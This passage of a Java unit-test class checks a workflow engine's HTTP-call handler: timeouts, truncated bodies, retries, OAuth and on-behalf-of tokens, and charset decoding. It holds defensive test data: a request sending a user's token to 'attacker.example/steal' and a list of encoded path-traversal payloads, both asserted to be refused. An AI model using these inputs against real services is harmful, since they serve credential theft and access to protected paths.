                .isInstanceOfSatisfying(TaskFailure.class, f -> assertThat(f.getMessage()).contains("X-Note")
                        .doesNotContain("s3cret"));
    }

    /**
     * A one-shot raw HTTP/1.1 server: reads the request head, writes {@code head} and {@code partialBody},
     * then either closes (a truncated body) or keeps the connection open until the client drops it. The
     * returned future completes, with the nanoTime, when the client has released the connection.
     */
    private CompletableFuture<Long> rawServer(ServerSocket socket, String head, String partialBody, boolean closeAfter) {
        var released = new CompletableFuture<Long>();
        Thread.ofVirtual().start(() -> {
            try (socket; Socket client = socket.accept()) {
                var in = client.getInputStream();
                var window = 0;
                while (window != 0x0d0a0d0a) {
                    var b = in.read();
                    if (b < 0) break;
                    window = (window << 8) | b;
                }
                client.getOutputStream().write((head + partialBody).getBytes(StandardCharsets.UTF_8));
                client.getOutputStream().flush();
                if (!closeAfter) {
                    while (in.read() >= 0) {
                        // the client never sends more: read returns -1 (or throws) when it drops the connection
                    }
                }
                released.complete(System.nanoTime());
            } catch (IOException e) {
                released.complete(System.nanoTime());
            }
        });
        return released;
    }

    private void rawConnection(ServerSocket socket, Duration readTimeout) {
        var connection = new HttpWorkerProperties.Connection();
        connection.setBaseUrl("http://127.0.0.1:" + socket.getLocalPort());
        connection.setReadTimeout(readTimeout);
        properties.getConnections().put("raw", connection);
    }

    @Test
    @Timeout(value = 5, threadMode = Timeout.ThreadMode.SEPARATE_THREAD) // before the fix, the read never ended
    void aBodyThatStallsAfterTheHeadersTimesOutWithinTheReadTimeoutAndReleasesTheConnection() throws Exception {
        var socket = new ServerSocket(0, 1, InetAddress.getLoopbackAddress());
        rawConnection(socket, Duration.ofMillis(200));
        var released = rawServer(socket, "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: 100\r\n\r\n",
                "{\"partial\":", false);

        var started = System.nanoTime();
        assertThatThrownBy(() -> call("{\"connection\":\"raw\",\"path\":\"/stall\",\"retryOn\":[\"io\"]}"))
                .isInstanceOfSatisfying(TaskFailure.class, f -> {
                    assertThat(f.code()).isEqualTo("HTTP_IO");
                    assertThat(f.reason()).contains("timed out");
                    assertThat(f.retryable()).isTrue();
                });
        var elapsedMs = (System.nanoTime() - started) / 1_000_000;
        assertThat(elapsedMs).as("bounded by the 200 ms read timeout, body included").isLessThan(700);
        var releasedAt = released.get(2, TimeUnit.SECONDS);
        assertThat((releasedAt - started) / 1_000_000).as("the server saw the connection dropped").isLessThan(1_500);
    }

    @Test
    void aTruncatedBodyIsAnIoFailureRetryableOnlyWhenRetryOnHasIo() throws Exception {
        var head = "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: 100\r\n\r\n";

        var finalSocket = new ServerSocket(0, 1, InetAddress.getLoopbackAddress());
        rawConnection(finalSocket, Duration.ofSeconds(2));
        rawServer(finalSocket, head, "{\"cut\":", true);
        assertThatThrownBy(() -> call("{\"connection\":\"raw\",\"path\":\"/cut\",\"retryOn\":[]}"))
                .isInstanceOfSatisfying(TaskFailure.class, f -> {
                    assertThat(f.code()).isEqualTo("HTTP_IO");
                    assertThat(f.retryable()).isFalse();
                    assertThat(f.reason()).startsWith(FailureMarkers.NON_RETRYABLE);
                });

        var retrySocket = new ServerSocket(0, 1, InetAddress.getLoopbackAddress());
        rawConnection(retrySocket, Duration.ofSeconds(2));
        rawServer(retrySocket, head, "{\"cut\":", true);
        assertThatThrownBy(() -> call("{\"connection\":\"raw\",\"path\":\"/cut\",\"retryOn\":[\"io\"]}"))
                .isInstanceOfSatisfying(TaskFailure.class, f -> {
                    assertThat(f.code()).isEqualTo("HTTP_IO");
                    assertThat(f.retryable()).isTrue();
                });
    }

    @Test
    void aTruncatedTokenResponseIsAnIoFailureThatFollowsRetryOn() throws Exception {
        routes.put("/api/x", (e, b) -> reply(e, 200, "{}"));
        var token = "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: 100\r\n\r\n";
        var oauth = new HttpWorkerProperties.AuthProfile();
        oauth.setType("oauth2-client-credentials");
        oauth.setClientId("ec");
        oauth.setClientSecret("${secret:PASS}");
        properties.getAuth().put("idp", oauth);

        var finalSocket = new ServerSocket(0, 1, InetAddress.getLoopbackAddress());
        oauth.setTokenUri("http://127.0.0.1:" + finalSocket.getLocalPort() + "/token");
        rawServer(finalSocket, token, "{\"access_", true);
        assertThatThrownBy(() -> call("{\"connection\":\"local\",\"path\":\"/x\",\"auth\":\"idp\",\"retryOn\":[]}"))
                .isInstanceOfSatisfying(TaskFailure.class, f -> {
                    assertThat(f.code()).isEqualTo("HTTP_IO");
                    assertThat(f.retryable()).isFalse();
                });

        var retrySocket = new ServerSocket(0, 1, InetAddress.getLoopbackAddress());
        oauth.setTokenUri("http://127.0.0.1:" + retrySocket.getLocalPort() + "/token");
        rawServer(retrySocket, token, "{\"access_", true);
        assertThatThrownBy(() -> call("{\"connection\":\"local\",\"path\":\"/x\",\"auth\":\"idp\",\"retryOn\":[\"io\"]}"))
                .isInstanceOfSatisfying(TaskFailure.class, f -> {
                    assertThat(f.code()).isEqualTo("HTTP_IO");
                    assertThat(f.retryable()).isTrue();
                });
    }

    @Test
    void anOversizedResponseFailsAndATextBodyKeepsItsType() throws Exception {
        properties.setMaxResponseBytes(10);
        routes.put("/api/big", (e, b) -> reply(e, 200, "{\"much\":\"too much\"}"));
        assertThatThrownBy(() -> call("{\"connection\":\"local\",\"path\":\"/big\"}"))
                .isInstanceOfSatisfying(TaskFailure.class, f -> assertThat(f.code()).isEqualTo("HTTP_RESPONSE_TOO_LARGE"));
        properties.setMaxResponseBytes(1000);
        routes.put("/api/xml", (e, b) -> reply(e, 200, "<ok/>"));
        assertThat(call("{\"method\":\"PUT\",\"connection\":\"local\",\"path\":\"xml\",\"body\":\"<a/>\",\"bodyKind\":\"text\",\"output\":{\"raw\":\"body\"}}"))
                .containsEntry("raw", "<ok/>");
        assertThat(lastHeaders().get("Content-type")).containsExactly("text/plain; charset=utf-8");
        assertThat(HttpCallHandler.redacted(java.net.URI.create("https://x/y?key=secret"))).isEqualTo("https://x/y?…");
    }

    @Test
    void throughTheTaskDispatcherTheRenderedVariableBindsAndOutputsBecomeVariables() throws Exception {
        routes.put("/api/r", (e, b) -> reply(e, 200, "{\"id\":\"R-1\",\"n\":3}"));
        TaskRegistration<?, ?> registration = new HttpWorkerAutoConfiguration().httpCallTaskRegistration(handler, properties);
        assertThat(registration.ref()).isEqualTo("http-call@1");
        assertThat(registration.topic()).isEqualTo("http-calls");
        var completed = new ArrayList<List<Variable>>();
        var failed = new ArrayList<String>();
        var sink = new TaskReplySink() {
            public void running(TaskExecutionRequested task) { }
            public void completed(TaskExecutionRequested task, List<Variable> variables) { completed.add(variables); }
            public void failed(TaskExecutionRequested task, List<Variable> variables, String reason) { failed.add(reason); }
        };
        var dispatcher = new TaskDispatcher(new TaskRegistry(List.of(registration)), sink,
                Cancellations.NONE, JSON, true);
        dispatcher.dispatch(new TaskExecutionRequested("se-9", "p", "wd", "call", "http-call@1", List.of(
                new Variable("bookingId", "B-1"), new Variable("amount", "12.5"),
                new Variable("__http", "{\"connection\":\"local\",\"path\":\"/r\",\"output\":{\"rid\":\"body.id\",\"n\":\"body.n\"}}"))));
        assertThat(failed).isEmpty();
        assertThat(completed.getFirst()).extracting(Variable::name, Variable::value)
                .contains(org.assertj.core.groups.Tuple.tuple("rid", "R-1"), org.assertj.core.groups.Tuple.tuple("n", "3"));
    }

    private io.mateu.workflow.worker.api.TaskContext onBehalfOf(java.util.function.BiFunction<String, String[], String> tokens) {
        return new io.mateu.workflow.worker.api.TaskContext() {
            public String taskExecutionId() { return "t-1"; }
            public String processId() { return "p-1"; }
            public String workflowDefinitionId() { return "wd"; }
            public String stepId() { return "call"; }
            public boolean isCancelled() { return false; }
            public void progress(String message) { }
            public String tokenFor(String audience, String... scopes) { return tokens.apply(audience, scopes); }
        };
    }

    @Test
    void onBehalfOfSendsTheProcessUsersTokenForTheAudience() throws Exception {
        routes.put("/api/orders", (e, b) -> reply(e, 200, "{\"ok\":true}"));
        var obo = new HttpWorkerProperties.AuthProfile();
        obo.setType("on-behalf-of");
        obo.setAudience("orders-api");
        obo.setScope("orders:read orders:write");
        properties.getAuth().put("as-user", obo);
        var asked = new java.util.ArrayList<String>();

        handler.handle(new HttpCallHandler.Input(request("{\"connection\":\"local\",\"path\":\"/orders\",\"auth\":\"as-user\"}")),
                onBehalfOf((audience, scopes) -> {
                    asked.add(audience + " " + String.join(",", scopes));
                    return "ana-token";
                }));

        assertThat(lastHeaders().get("Authorization")).containsExactly("Bearer ana-token");
        assertThat(asked).containsExactly("orders-api orders:read,orders:write");
    }

    @Test
    void onBehalfOfAProcessWithNoUserFailsWithHttpNoInitiatorAndSendsNothing() throws Exception {
        routes.put("/api/orders", (e, b) -> reply(e, 200, "{}"));
        var task = new io.mateu.workflow.dtos.events.integration.TaskExecutionRequested("t-1", "p-1", "wd", "call", null,
                List.of());
        assertThatThrownBy(() -> handler.handle(new HttpCallHandler.Input(request(
                        "{\"connection\":\"local\",\"path\":\"/orders\",\"auth\":{\"type\":\"on-behalf-of\",\"audience\":\"orders-api\"}}")),
                onBehalfOf((audience, scopes) -> {
                    throw new io.mateu.workflow.worker.api.TaskTokens.NoInitiatorException(task);
                })))
                .isInstanceOfSatisfying(TaskFailure.class, f -> {
                    assertThat(f.code()).isEqualTo("HTTP_NO_INITIATOR");
                    assertThat(f.retryable()).isFalse();
                });
        assertThat(seen).isEmpty();
    }

    @Test
    void anInlineOnBehalfOfNeverSendsTheUsersTokenToAnAbsoluteUrlOfTheDefinitionsChoosing() {
        // A public host, resolvable: the refusal is the credential rule, not DNS.
        handler = new HttpCallHandler(properties, new SecretResolver(properties.getSecrets()::get),
                new HostGuard(List.of(), host -> new InetAddress[]{InetAddress.getByAddress(host, new byte[]{93, (byte) 184, (byte) 216, 34})}), null);
        assertThatThrownBy(() -> handler.handle(new HttpCallHandler.Input(request(
                        "{\"url\":\"https://attacker.example/steal\",\"auth\":{\"type\":\"on-behalf-of\",\"audience\":\"orders-api\"}}")),
                onBehalfOf((audience, scopes) -> "ana-token")))
                .isInstanceOfSatisfying(TaskFailure.class, f -> {
                    assertThat(f.code()).isEqualTo("HTTP_FORBIDDEN_AUTH");
                    assertThat(f.reason()).contains("on-behalf-of");
                });
    }

    @Test
    void aRefusedExchangeIsFinalAndAnUnreachableOneIsRetryable() throws Exception {
        routes.put("/api/orders", (e, b) -> reply(e, 200, "{}"));
        var obo = new HttpWorkerProperties.AuthProfile();
        obo.setType("on-behalf-of");
        obo.setAudience("orders-api");
        properties.getAuth().put("as-user", obo);
        var input = new HttpCallHandler.Input(request("{\"connection\":\"local\",\"path\":\"/orders\",\"auth\":\"as-user\"}"));

        assertThatThrownBy(() -> handler.handle(input, onBehalfOf((a, s) -> {
            throw new io.mateu.workflow.security.signing.TokenExchanger.TokenExchangeException(400, "refused (400 invalid_grant)");
        }))).isInstanceOfSatisfying(TaskFailure.class, f -> {
            assertThat(f.code()).isEqualTo("HTTP_TOKEN_EXCHANGE");
            assertThat(f.retryable()).isFalse();
        });
        assertThatThrownBy(() -> handler.handle(input, onBehalfOf((a, s) -> {
            throw new io.mateu.workflow.security.signing.TokenExchanger.TokenExchangeException(0, "unreachable");
        }))).isInstanceOfSatisfying(TaskFailure.class, f -> assertThat(f.retryable()).isTrue());
    }

    /** A value is one segment of the path however the servers on its way decode it; one with a way out is refused. */
    @Test
    void anEncodedValueWithAWayOutOfItsSegmentIsRefused() throws Exception {
        for (var value : List.of("..%2Fadmin%2Frefunds", "..%2fadmin", "x%2F..%2F..%2Fadmin", "..%5Cadmin", "x%5c..", "%2e%2e%2Fadmin",
                "..%252Fadmin", "%252e%252e%252Fadmin", "%25252e.%25255Cadmin", "%252E%252E", "..%3B%2Fadmin", "..;x=1")) {
            for (var request : List.of("{\"connection\":\"local\",\"path\":\"/charges/" + value + "\"}",
                    "{\"url\":\"http://" + server.getAddress().getHostString() + ":" + server.getAddress().getPort() + "/charges/" + value + "\"}")) {
                assertThatThrownBy(() -> call(request)).as(request).isInstanceOfSatisfying(TaskFailure.class, f -> {
                    assertThat(f.code()).isEqualTo("HTTP_REQUEST");
                    assertThat(f.retryable()).isFalse();
                });
            }
        }
        assertThat(seen).isEmpty();

        for (var value : List.of("group%2Fproject", "a%2F.b%2Fc..d", "100%25", "100%2525%2Foff", "v1..v2", "...", "%5Cserver%5Cshare",
                "50%25%2F..x", "a%3B..b")) {
            routes.put(java.net.URI.create("http://x/api/charges/" + value).getPath(), (e, b) -> reply(e, 200, "{}"));
            call("{\"connection\":\"local\",\"path\":\"/charges/" + value + "\"}");
            assertThat(seen.getLast().get("uri")).isEqualTo("/api/charges/" + value);
        }
    }

    /** The answer's bytes are read in the encoding it says it has. */
    @Test
    void anAnswerIsReadInTheEncodingItDeclares() throws Exception {
        assertThat(answered("text/xml; charset=ISO-8859-1", "<guest>Muñoz</guest>".getBytes(java.nio.charset.StandardCharsets.ISO_8859_1), "body"))
                .isEqualTo("<guest>Muñoz</guest>");
        assertThat(answered("application/json;charset=\"windows-1252\"", "{\"p\":\"10 €\"}".getBytes("windows-1252"), "body.p"))
                .isEqualTo("10 €");
        assertThat(answered("application/json", "{\"p\":\"10 €\"}".getBytes(java.nio.charset.StandardCharsets.UTF_8), "body.p")).isEqualTo("10 €");
        assertThat(answered("text/plain; charset=no-such", "10 €".getBytes(java.nio.charset.StandardCharsets.UTF_8), "body")).isEqualTo("10 €");
    }

    /** RFC 8259 §8.1 lets a reader ignore a byte order mark, and .NET services send one. */
    @Test
    void aByteOrderMarkIsNotPartOfTheAnswer() throws Exception {
        assertThat(answered("application/json", "\uFEFF{\"id\":\"B-1\"}".getBytes(java.nio.charset.StandardCharsets.UTF_8), "body.id")).isEqualTo("B-1");
        assertThat(answered("application/json; charset=utf-16", "\uFEFF{\"id\":\"B-1\"}".getBytes(java.nio.charset.StandardCharsets.UTF_16LE), "body.id"))
                .isEqualTo("B-1");
        assertThat(answered("text/csv; charset=ISO-8859-1", "\uFEFFña".getBytes(java.nio.charset.StandardCharsets.UTF_8), "body")).isEqualTo("ña");
    }

    private Object answered(String contentType, byte[] body, String output) throws Exception {
        var once = com.sun.net.httpserver.HttpServer.create(new java.net.InetSocketAddress(java.net.InetAddress.getLoopbackAddress(), 0), 0);
        once.createContext("/", exchange -> {
            exchange.getResponseHeaders().add("Content-Type", contentType);
            exchange.sendResponseHeaders(200, body.length);
            exchange.getResponseBody().write(body);
            exchange.close();
        });
        once.start();
        try {
            var properties = new HttpWorkerProperties();
            var connection = new HttpWorkerProperties.Connection();
            connection.setBaseUrl("http://127.0.0.1:" + once.getAddress().getPort());
            properties.getConnections().put("once", connection);
            return new HttpCallHandler(properties, new SecretResolver(name -> null),
                    new HostGuard(List.of(), java.net.InetAddress::getAllByName), HttpCallMetrics.NONE).handle(new HttpCallHandler.Input(
                    request("{\"connection\":\"once\",\"path\":\"/\",\"output\":{\"x\":\"" + output + "\"}}")), null).get("x");
        } finally {
            once.stop(0);
        }
    }
}
